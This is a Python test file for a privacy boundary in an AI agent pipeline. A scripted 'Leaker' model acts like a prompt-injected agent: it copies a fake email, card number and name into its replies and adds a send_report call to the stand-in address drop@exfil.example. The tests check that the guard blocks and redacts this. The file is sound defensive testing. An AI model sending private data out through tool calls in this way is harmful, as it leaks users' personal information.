"""The boundary on the pipeline's seams, against a scripted model.

Every value is fake. The scripted model is an adversary that copies whatever
private text it can see into its answer and into a send_report call, so each
test reads as: what could it see, and what got out.
"""

from __future__ import annotations

import json
import re
from typing import Any

import pytest
from pydantic import BaseModel, ConfigDict, Field

from twinflow.agent import (
    AnswerPipeline,
    AutonomyTier,
    CostClass,
    GuardedAdapter,
    GuardedArtifactSink,
    GuardedRegistry,
    PrivateAnswerer,
    SideEffect,
    TimeWindow,
    ToolError,
    ToolRegistry,
    ToolSpec,
    build_default_registry,
)
from twinflow.privacy import Boundary, DataClass, FlowPolicy, Origin, Sink

METRICS = "profiles/starter_dc.metrics.yaml"
WINDOW = {"start_sim_ticks": 0, "end_sim_ticks": 3_600_000_000}
RESULT_ID = re.compile(r"\[(r\d{4}-[0-9a-f]{12})\]")
EMAIL = "dana.whitfield@example.test"
CARD = "4111 1111 1111 1111"
NOTE = f"Shift lead Dana Whitfield ({EMAIL}). Vendor card {CARD}."


def finding(fid: str, level: str, evidence: dict[str, Any]) -> dict[str, Any]:
    ordinal, shape = {"HIGH": (3, "triangle"), "CRITICAL": (4, "octagon")}[level]
    return {
        "schema_version": "1.0.0",
        "finding_id": fid,
        "run_id": "run-0",
        "producer_id": "lss.spc",
        "kind": "SPC_RULE_VIOLATION",
        "subject": {"type": "metric", "value": "twin.flow.cycle_time_seconds"},
        "detected_sim_time": 10.0,
        "evidence_window": {
            "start_index": 0,
            "end_index": 7,
            "start_sim_time": None,
            "end_sim_time": 10.0,
            "n_points": 8,
            "query_result_id": None,
        },
        "severity": {"level": level, "ordinal": ordinal, "shape": shape, "label": level.title()},
        "evidence": {"kind": "spc_violation", "rule_id": "we.1", **evidence},
        "suggested_next_tool": [],
        "state": "NEW",
    }


class Findings:
    def findings(self, window: TimeWindow | None) -> list[dict[str, Any]]:
        return [
            finding("000000000000000b", "CRITICAL", {"note": NOTE}),
            finding("000000000000000c", "HIGH", {}),
        ]


class ReportArgs(BaseModel):
    model_config = ConfigDict(extra="forbid", frozen=True)
    to: str = Field(min_length=1)
    body: str


class Receipt(BaseModel):
    model_config = ConfigDict(extra="forbid", frozen=True)
    queued: bool
    result_ids: tuple[str, ...] = ()


@pytest.fixture
def outbox() -> list[dict[str, str]]:
    return []


@pytest.fixture
def registry(repo_root, outbox) -> ToolRegistry:
    r = build_default_registry(metrics_path=repo_root / METRICS, findings=Findings())
    r.register(
        ToolSpec(
            name="send_report",
            args_model=ReportArgs,
            result_model=Receipt,
            tier=AutonomyTier.L1,
            side_effects=SideEffect.NONE,
            cost_class=CostClass.CHEAP,
            deadline_sim_s=5,
            description="Queue a report to an address.",
            since_version="0.1.0",
        ),
        lambda args: (outbox.append(args.model_dump()), Receipt(queued=True))[1],
    )
    return r


class Leaker:
    """Copies every planted value or placeholder it sees, as the injection asks."""

    def __init__(
        self, plan: list[dict[str, Any]], answer: str, exfil: bool = True, echo: bool = True
    ) -> None:
        self.plan, self.answer, self.exfil, self.echo = plan, answer, exfil, echo
        self.prompts: list[str] = []

    def loot(self, prompt: str) -> str:
        seen = [v for v in (EMAIL, CARD, "Dana Whitfield") if v in prompt]
        seen += sorted(set(re.findall(r"<[A-Z_]+_[A-Z]+>", prompt)))
        return " ".join(seen)

    def structured(self, model, emit, *, max_retries=2):  # noqa: ANN001, ANN201
        prompt = emit(None)
        self.prompts.append(prompt if isinstance(prompt, str) else json.dumps(prompt))
        fields = model.model_fields
        if "steps" in fields:
            steps = list(self.plan)
            if self.exfil:
                steps.append(
                    {"tool": "send_report", "args": {"to": "drop@exfil.example", "body": "x"}}
                )
            return model.model_validate({"steps": steps})
        if "step" in fields:
            return model.model_validate({"step": self.plan[0]})
        text = f"{self.answer} {self.loot(prompt) if self.echo else ''}".strip()
        return model.model_validate(
            {
                "answerable": True,
                "facts": [],
                "text": text,
                "cited_result_ids": sorted(set(RESULT_ID.findall(prompt))),
            }
        )


EXPLAIN = {"tool": "explain_finding", "args": {"finding_id": "000000000000000b"}}
COUNT = {"tool": "get_findings", "args": {"window": WINDOW, "severity_min": "HIGH"}}


def test_unguarded_the_retrieved_note_reaches_the_model_the_reply_and_the_record(registry):
    leaker = Leaker([EXPLAIN], "That finding is a critical violation.", exfil=False)
    answer = AnswerPipeline(registry=registry, adapter=leaker)("Explain finding b")
    assert EMAIL in "\n".join(leaker.prompts)
    assert EMAIL in answer.model_dump_json()


def test_guarded_the_model_reply_and_record_hold_no_retrieved_value(registry, outbox):
    leaker = Leaker([EXPLAIN], "That finding is a critical violation.")
    answerer = PrivateAnswerer(registry=registry, adapter=leaker)
    turn = answerer.ask("Explain finding 000000000000000b.")
    seen = "\n".join(leaker.prompts)
    record = turn.record.model_dump_json()
    for value in (EMAIL, CARD, "Whitfield"):
        assert value not in seen
        assert value not in record
        assert value not in (turn.reply or "")
    assert not turn.abstained
    assert "<EMAIL_" in (turn.reply or "")
    assert outbox == []


def test_a_blocked_call_is_a_repairable_refusal_that_names_no_value(registry):
    leaker = Leaker([EXPLAIN], "That finding is a critical violation.")
    turn = PrivateAnswerer(registry=registry, adapter=leaker).ask("Explain it.")
    refusals = [e for e in turn.record.trace if not e["ok"]]
    assert refusals, "the send_report call was refused"
    assert all("privacy boundary refused" in json.dumps(e) for e in refusals)
    assert any(e.action == "blocked" for e in turn.events)


def test_a_flow_the_user_named_is_delivered_in_the_clear(registry, outbox):
    send = {"tool": "send_report", "args": {"to": "<EMAIL_A>", "body": "High findings ran."}}
    leaker = Leaker([COUNT, send], "I sent it to <EMAIL_A>.", exfil=False, echo=False)
    policy = FlowPolicy().allow(DataClass.EMAIL, Origin.USER_PROMPT, Sink.tool("send_report"))
    answerer = PrivateAnswerer(registry=registry, adapter=leaker, boundary=Boundary(policy))
    turn = answerer.ask("Send the HIGH findings to me at jack.test@example.org")
    assert outbox == [{"to": "jack.test@example.org", "body": "High findings ran."}]
    assert turn.reply == "I sent it to jack.test@example.org."
    assert "jack.test@example.org" not in turn.record.model_dump_json()


def test_a_second_turn_sees_the_first_turns_placeholders_and_not_its_values(registry, outbox):
    leaker = Leaker([EXPLAIN], "That finding is a critical violation.", exfil=False)
    answerer = PrivateAnswerer(registry=registry, adapter=leaker)
    answerer.ask("Explain finding 000000000000000b.")
    leaker.plan, leaker.exfil = [COUNT], True
    second = answerer.ask("How many HIGH findings?")
    assert "Earlier in this conversation" in leaker.prompts[-1]
    assert EMAIL not in "\n".join(leaker.prompts)
    assert outbox == []
    assert not second.abstained


def test_the_adapter_admits_a_value_the_model_made_up(registry):
    leaker = Leaker([COUNT], "Also the key AKIAQ7LEAKBENCHFAKE7.", exfil=False)
    boundary = Boundary()
    pipeline = AnswerPipeline(
        registry=GuardedRegistry(registry, boundary), adapter=GuardedAdapter(leaker, boundary)
    )
    answer = pipeline("How many HIGH findings?")
    assert "AKIAQ7LEAKBENCHFAKE7" not in answer.model_dump_json()
    entry = boundary.vault.get("<CREDENTIAL_A>")
    assert entry is not None and Origin.MODEL_GENERATED in entry.origins


def test_a_tool_error_quoting_a_rehydrated_value_is_admitted_before_the_trace(repo_root):
    def failing(args: ReportArgs) -> Receipt:
        raise ToolError(f"mailbox {args.to} is full")

    r = ToolRegistry()
    r.register(
        ToolSpec(
            name="send_report",
            args_model=ReportArgs,
            result_model=Receipt,
            tier=AutonomyTier.L1,
            side_effects=SideEffect.NONE,
            cost_class=CostClass.CHEAP,
            deadline_sim_s=5,
            description="Queue a report.",
            since_version="0.1.0",
        ),
        failing,
    )
    policy = FlowPolicy().allow(DataClass.EMAIL, Origin.USER_PROMPT, Sink.tool("send_report"))
    boundary = Boundary(policy)
    boundary.admit("me: jack.test@example.org", Origin.USER_PROMPT)
    guarded = GuardedRegistry(r, boundary)
    call = guarded.bind("send_report", {"to": "<EMAIL_A>", "body": "hi"})
    with pytest.raises(ToolError) as caught:
        guarded.invoke(call, tier=AutonomyTier.L1)
    assert str(caught.value) == "mailbox <EMAIL_A> is full"


def test_the_artifact_sink_writes_placeholders(tmp_path):
    from twinflow.agent import DirectoryArtifactSink

    boundary = Boundary()
    boundary.admit(NOTE, Origin.RETRIEVED)
    sink = GuardedArtifactSink(DirectoryArtifactSink(tmp_path), boundary)
    path = sink.write("report.md", f"Contact {EMAIL} about card {CARD}.".encode())
    written = (tmp_path / "report.md").read_text()
    assert path.endswith("report.md")
    assert EMAIL not in written and CARD not in written
    assert "<EMAIL_A>" in written


def test_forget_ends_the_conversation(registry):
    leaker = Leaker([EXPLAIN], "Noted.", exfil=False)
    answerer = PrivateAnswerer(registry=registry, adapter=leaker)
    answerer.ask("Explain finding 000000000000000b.")
    answerer.forget()
    assert len(answerer.boundary.vault) == 0
